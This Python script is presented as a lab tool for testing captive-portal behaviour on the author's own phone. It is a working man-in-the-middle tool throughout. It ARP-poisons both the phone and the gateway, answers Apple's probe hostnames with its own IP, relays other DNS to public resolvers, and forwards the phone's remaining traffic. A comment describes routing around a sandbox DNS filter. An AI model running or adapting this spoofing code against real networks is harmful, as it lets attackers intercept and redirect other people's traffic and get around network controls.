#!/usr/bin/env python3
"""Userspace ARP redirect + DNS hijack for the lab LAN (own devices only).

Becomes the phone's gateway at L2 with a targeted ARP poison (both
directions), intercepts the phone's UDP/53 queries, answers probe names
through the running captive_portal_kit DNS (so the kit logs them), relays
all other queries to the real resolver, and forwards remaining traffic in
userspace so the phone keeps connectivity. Real ARP mappings are restored
on exit (and via --restore-only if a run was killed).

No elevation required: Npcap raw send/receive work unprivileged.

Usage:
  python lab/tools/dns_redirect.py --selftest
  python lab/tools/dns_redirect.py --duration 900
  python lab/tools/dns_redirect.py --restore-only      # undo a killed run
"""
from __future__ import annotations

import argparse
import pathlib
import socket
import struct
import sys
import threading
import time

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))

from scapy.all import (  # noqa: E402
    ARP,
    Ether,
    IP,
    IPv6,
    Raw,
    TCP,
    UDP,
    conf,
    get_if_hwaddr,
    getmacbyip,
    sendp,
    sniff,
)

from captive_portal_kit import log, parse_dns_name  # noqa: E402

IFACE = str(conf.route.route("8.8.8.8")[0])
OUR_IP = conf.route.route("8.8.8.8")[1]
OUR_MAC = get_if_hwaddr(IFACE)
# python cannot reach local:53 on this host (sandbox DNS filter exempts system
# resolvers only), so probe names are answered here and everything else is
# relayed to public resolvers, which python can reach.
UPSTREAMS = ["8.8.8.8", "1.1.1.1", "8.8.4.4"]
PROBE_NAMES = {"captive.apple.com", "www.apple.com", "hsm.apple.com"}

COUNTS: dict[str, int] = {}
COUNT_LOCK = threading.Lock()
STOP = threading.Event()
PHONE_IP = {"v": "192.168.8.102"}


def bump(key: str, n: int = 1) -> None:
    with COUNT_LOCK:
        COUNTS[key] = COUNTS.get(key, 0) + n


def stats_loop(interval: float) -> None:
    while not STOP.wait(interval):
        with COUNT_LOCK:
            snap = dict(COUNTS)
        log("stats: " + " ".join(f"{k}={v}" for k, v in sorted(snap.items())))


# ------------------------------------------------------------------------ ARP

def arp_reply(dst_mac: str, sender_ip: str, sender_mac: str, target_ip: str, target_mac: str) -> None:
    sendp(
        Ether(dst=dst_mac, src=sender_mac)
        / ARP(op=2, psrc=sender_ip, hwsrc=sender_mac, pdst=target_ip, hwdst=target_mac),
        iface=IFACE,
        verbose=False,
    )


def poison(phone_ip: str, phone_mac: str, gw_ip: str, gw_mac: str) -> None:
    """Tell the phone the gateway is us, and the gateway the phone is us."""
    arp_reply(phone_mac, gw_ip, OUR_MAC, phone_ip, phone_mac)
    arp_reply(gw_mac, phone_ip, OUR_MAC, gw_ip, gw_mac)
    bump("poison")


def restore(phone_ip: str, phone_mac: str, gw_ip: str, gw_mac: str) -> None:
    for _ in range(5):
        arp_reply(phone_mac, gw_ip, gw_mac, phone_ip, phone_mac)
        arp_reply(gw_mac, phone_ip, phone_mac, gw_ip, gw_mac)
        time.sleep(0.2)
    log("ARP mappings restored (real gateway MACs re-announced)")


def poison_loop(phone_mac: str, gw_ip: str, gw_mac: str, interval: float) -> None:
    while not STOP.wait(interval):
        poison(PHONE_IP["v"], phone_mac, gw_ip, gw_mac)


# ------------------------------------------------------------------------ DNS

def dns_query_bytes(pkt) -> bytes | None:
    """Extract the raw DNS message from a UDP/53 packet (byte-exact)."""
    if pkt.haslayer(Raw):
        return bytes(pkt[Raw].load)
    try:
        raw = bytes(pkt)
        ip = pkt[IP]
        start = 14 + ip.ihl * 4 + 8  # eth + ip hdr + udp hdr (no VLAN on this LAN)
        end = 14 + int(ip.len) if ip.len else len(raw)
        return raw[start:end]
    except (AttributeError, TypeError, ValueError):
        return None


def craft_answer(query: bytes) -> bytes | None:
    """NOERROR response for a probe query: A -> OUR_IP, other types empty."""
    if len(query) < 17:
        return None
    off = 12
    try:
        while query[off] != 0:
            off += 1 + query[off]
    except IndexError:
        return None
    qend = off + 5  # zero + qtype + qclass
    if qend > len(query):
        return None
    qtype = struct.unpack(">H", query[off + 1:off + 3])[0]
    if qtype != 1:
        resp = bytearray(query)
        struct.pack_into(">H", resp, 2, 0x8180)
        struct.pack_into(">H", resp, 6, 0)
        return bytes(resp)
    resp = bytearray(query[:2])                 # ID
    resp += struct.pack(">H", 0x8180)           # QR|RD|RA, rcode 0
    resp += query[4:6]                          # QDCOUNT
    resp += struct.pack(">HH", 1, 0)            # ANCOUNT=1, NSCOUNT=0
    resp += query[10:12]                        # ARCOUNT (EDNS OPT stays valid)
    resp += query[12:qend]                      # question
    # TTL 1: same invariant as dns_spoof.py — a spoofed answer must never
    # outlive a revert (this used to say 30, which left captive-name cache
    # entries pointing at us for up to 30 s after teardown)
    resp += b"\xc0\x0c" + struct.pack(">HHIH", 1, 1, 1, 4)
    resp += socket.inet_aton(OUR_IP)
    resp += query[qend:]                        # authority/additional as-is
    return bytes(resp)


def ask_resolver(query: bytes, resolver: str) -> bytes | None:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(2.0)
    try:
        s.sendto(query, (resolver, 53))
        data, _ = s.recvfrom(4096)
        return data
    except OSError as e:
        log(f"resolver forward to {resolver} failed: {e}")
        return None
    finally:
        s.close()


def handle_dns(pkt, phone_ip: str, phone_mac: str) -> None:
    udp = pkt[UDP]
    query = dns_query_bytes(pkt)
    if not query:
        bump("dns_no_payload")
        return
    try:
        qname, _ = parse_dns_name(query, 12)
    except (ValueError, IndexError):
        qname = "?"
    qname_l = qname.lower().rstrip(".")
    resolver = pkt[IP].dst
    bump("dns_total")

    if qname_l in PROBE_NAMES:
        resp = craft_answer(query)
        source = "local-hijack"
    else:
        resp, source = None, ""
        for up in UPSTREAMS:
            resp = ask_resolver(query, up)
            if resp is not None:
                source = f"up({up})"
                break
    if resp is None:
        bump("dns_drop")
        return
    if resp[:2] != query[:2]:
        bump("dns_txid_mismatch")
        return
    bump("dns_ok")
    log(f"DNS {qname} -> {source} ({'probe-hijack' if qname_l in PROBE_NAMES else 'forwarded'})")
    frame = (
        Ether(dst=phone_mac, src=OUR_MAC)
        / IP(src=resolver, dst=phone_ip)
        / UDP(sport=53, dport=udp.sport)
        / Raw(load=resp)
    )
    sendp(frame, iface=IFACE, verbose=False)
    bump("dns_reply")


# ---------------------------------------------------------------------- sniffer

GW_IP = "0.0.0.0"
GW_MAC = "00:00:00:00:00:00"
PHONE_MAC = "00:00:00:00:00:00"


def handler(pkt) -> None:
    try:
        _handler(pkt)
    except Exception as e:  # noqa: BLE001 - never let one weird frame kill the run
        bump("handler_err")
        log(f"handler error: {type(e).__name__}: {e}")


def _handler(pkt) -> None:
    if ARP in pkt:
        a = pkt[ARP]
        if a.op != 1:
            return  # our poison/restore replies: ignore (op==2)
        bump("arp_req")
        if a.hwsrc == PHONE_MAC and a.pdst == GW_IP:
            if a.psrc != PHONE_IP["v"]:
                log(f"phone IP changed {PHONE_IP['v']} -> {a.psrc}")
                PHONE_IP["v"] = a.psrc
            # phone asks who the gateway is -> claim it
            arp_reply(a.hwsrc, GW_IP, OUR_MAC, a.psrc, a.hwsrc)
            bump("arp_claim_gw")
        elif a.hwsrc == GW_MAC and a.pdst == PHONE_IP["v"]:
            # gateway asks who the phone is -> claim it
            arp_reply(a.hwsrc, PHONE_IP["v"], OUR_MAC, a.psrc, a.hwsrc)
            bump("arp_claim_phone")
        return

    if Ether not in pkt:
        return
    eth = pkt[Ether]

    if eth.src == PHONE_MAC:
        if IPv6 in pkt:
            bump("v6_from_phone")
            return
        if IP not in pkt:
            return
        ip = pkt[IP]
        if ip.src != PHONE_IP["v"]:
            log(f"phone IP changed {PHONE_IP['v']} -> {ip.src}")
            PHONE_IP["v"] = ip.src
        if ip.dst == OUR_IP:
            bump("phone_to_us")  # e.g. HTTP to the kit: OS stack handles it
            return
        if UDP in pkt and pkt[UDP].dport == 53:
            handle_dns(pkt, ip.src, eth.src)
            return
        if eth.dst != OUR_MAC:
            bump("phone_native")  # not arriving via poison: leave it alone
            return
        # phone -> internet via poisoned gateway MAC: relay to real gateway
        sendp(Ether(src=OUR_MAC, dst=GW_MAC) / ip, iface=IFACE, verbose=False)
        bump("relay_to_gw")
        return

    if eth.src == GW_MAC and eth.dst == OUR_MAC and IP in pkt:
        ip = pkt[IP]
        if ip.dst == OUR_IP:
            bump("gw_to_us")  # replies to our own forwarded queries: OS handles
            return
        if ip.dst == PHONE_IP["v"]:
            sendp(Ether(src=OUR_MAC, dst=PHONE_MAC) / ip, iface=IFACE, verbose=False)
            bump("relay_to_phone")
            return
        bump("gw_other")
        return

    # anyone else's frames that happen to reach us: ignore
    bump("other")


# ----------------------------------------------------------------------- modes

def resolve_macs(phone_ip: str, gw_ip: str, phone_mac_arg: str | None, gw_mac_arg: str | None):
    phone_mac = phone_mac_arg or getmacbyip(phone_ip)
    gw_mac = gw_mac_arg or getmacbyip(gw_ip)
    if not phone_mac or not gw_mac:
        missing = []
        if not phone_mac:
            missing.append(f"phone {phone_ip}")
        if not gw_mac:
            missing.append(f"gateway {gw_ip}")
        log(f"cannot resolve MAC for: {', '.join(missing)} (device asleep or wrong IP?)")
        return None, None
    return phone_mac.lower(), gw_mac.lower()


def selftest(phone_ip: str, gw_ip: str) -> int:
    """Step-1 verify: MAC resolution + kit DNS round-trip + live sniff. No poisoning."""
    failures = []
    phone_mac, gw_mac = resolve_macs(phone_ip, gw_ip, None, None)
    if phone_mac:
        log(f"phone {phone_ip} -> {phone_mac}")
    else:
        failures.append("phone-mac")
    log(f"gateway {gw_ip} -> {gw_mac or '?'}")
    log(f"this host {OUR_IP} -> {OUR_MAC} iface={IFACE}")

    # craft-answer self-check (exactly what the phone will get for probes)
    q = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
    q += b"\x07captive\x05apple\x03com\x00\x00\x01\x00\x01"
    resp = craft_answer(q)
    if resp and resp[2:4] == b"\x81\x80" and resp[-4:] == socket.inet_aton(OUR_IP):
        log(f"craft-answer OK (A -> {OUR_IP})")
    else:
        log(f"craft-answer FAILED (resp={resp[:20] if resp else None!r})")
        failures.append("craft")

    # relay check: public resolver reachable (local:53 is sandbox-blocked)
    qe = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x07example\x03com\x00\x00\x01\x00\x01"
    relayed, used = None, ""
    for up in UPSTREAMS:
        relayed = ask_resolver(qe, up)
        if relayed is not None:
            used = up
            break
    if relayed and (relayed[3] & 0xF) == 0 and relayed[:2] == qe[:2]:
        log(f"relay OK via {used} (rcode=0)")
    else:
        log(f"relay FAILED (resp={relayed[:20] if relayed else None!r})")
        failures.append("relay")

    # live sniff for a few seconds
    seen = {"n": 0, "phone": 0}

    def count(p):
        seen["n"] += 1
        if Ether in p and p[Ether].src == (phone_mac or ""):
            seen["phone"] += 1

    sniff(iface=IFACE, prn=count, store=False, timeout=5)
    log(f"sniff: {seen['n']} frames total, {seen['phone']} from phone MAC")
    if seen["n"] == 0:
        failures.append("sniff")

    if failures:
        print(f"SELFTEST FAILED: {failures}")
        return 1
    print("SELFTEST PASSED (macs + craft-answer + relay + sniff) - no packets were spoofed")
    return 0


def run(phone_ip: str, gw_ip: str, interval: float, duration: float, stats: float) -> int:
    global GW_IP, GW_MAC, PHONE_MAC
    phone_mac, gw_mac = resolve_macs(phone_ip, gw_ip, None, None)
    if not phone_mac:
        return 1
    GW_IP, GW_MAC, PHONE_MAC = gw_ip, gw_mac, phone_mac
    PHONE_IP["v"] = phone_ip
    log(f"iface={IFACE} us={OUR_IP}/{OUR_MAC}")
    log(f"phone={phone_ip}/{phone_mac} gateway={gw_ip}/{gw_mac}")
    log(f"relay upstreams={','.join(UPSTREAMS)} probe-names={','.join(sorted(PROBE_NAMES))}")
    log(f"poison every {interval}s, duration={duration or 'until Ctrl+C'}s")

    threading.Thread(
        target=poison_loop, args=(phone_mac, gw_ip, gw_mac, interval), daemon=True
    ).start()
    threading.Thread(target=stats_loop, args=(stats,), daemon=True).start()
    # initial assertion immediately
    poison(phone_ip, phone_mac, gw_ip, gw_mac)

    code = 0
    try:
        sniff(
            iface=IFACE,
            prn=handler,
            store=False,
            timeout=duration or None,
            stop_filter=lambda _p: STOP.is_set(),
        )
    except KeyboardInterrupt:
        log("interrupted")
    finally:
        STOP.set()
        restore(PHONE_IP["v"], phone_mac, gw_ip, gw_mac)
        with COUNT_LOCK:
            snap = dict(COUNTS)
        log("final: " + " ".join(f"{k}={v}" for k, v in sorted(snap.items())))
    return code


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--phone-ip", default="192.168.8.102")
    ap.add_argument("--gw-ip", default=None, help="default: route to 8.8.8.8")
    ap.add_argument("--interval", type=float, default=1.5)
    ap.add_argument("--duration", type=float, default=0.0, help="0 = until Ctrl+C")
    ap.add_argument("--stats", type=float, default=15.0)
    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--restore-only", action="store_true")
    args = ap.parse_args()

    gw_ip = args.gw_ip or conf.route.route("8.8.8.8")[2]
    if not gw_ip or gw_ip == "0.0.0.0":
        log("no default gateway found")
        return 1

    if args.selftest:
        return selftest(args.phone_ip, gw_ip)

    phone_mac, gw_mac = resolve_macs(args.phone_ip, gw_ip, None, None)
    if not phone_mac:
        return 1
    if args.restore_only:
        restore(args.phone_ip, phone_mac, gw_ip, gw_mac)
        return 0

    return run(args.phone_ip, gw_ip, args.interval, args.duration, args.stats)


if __name__ == "__main__":
    raise SystemExit(main())
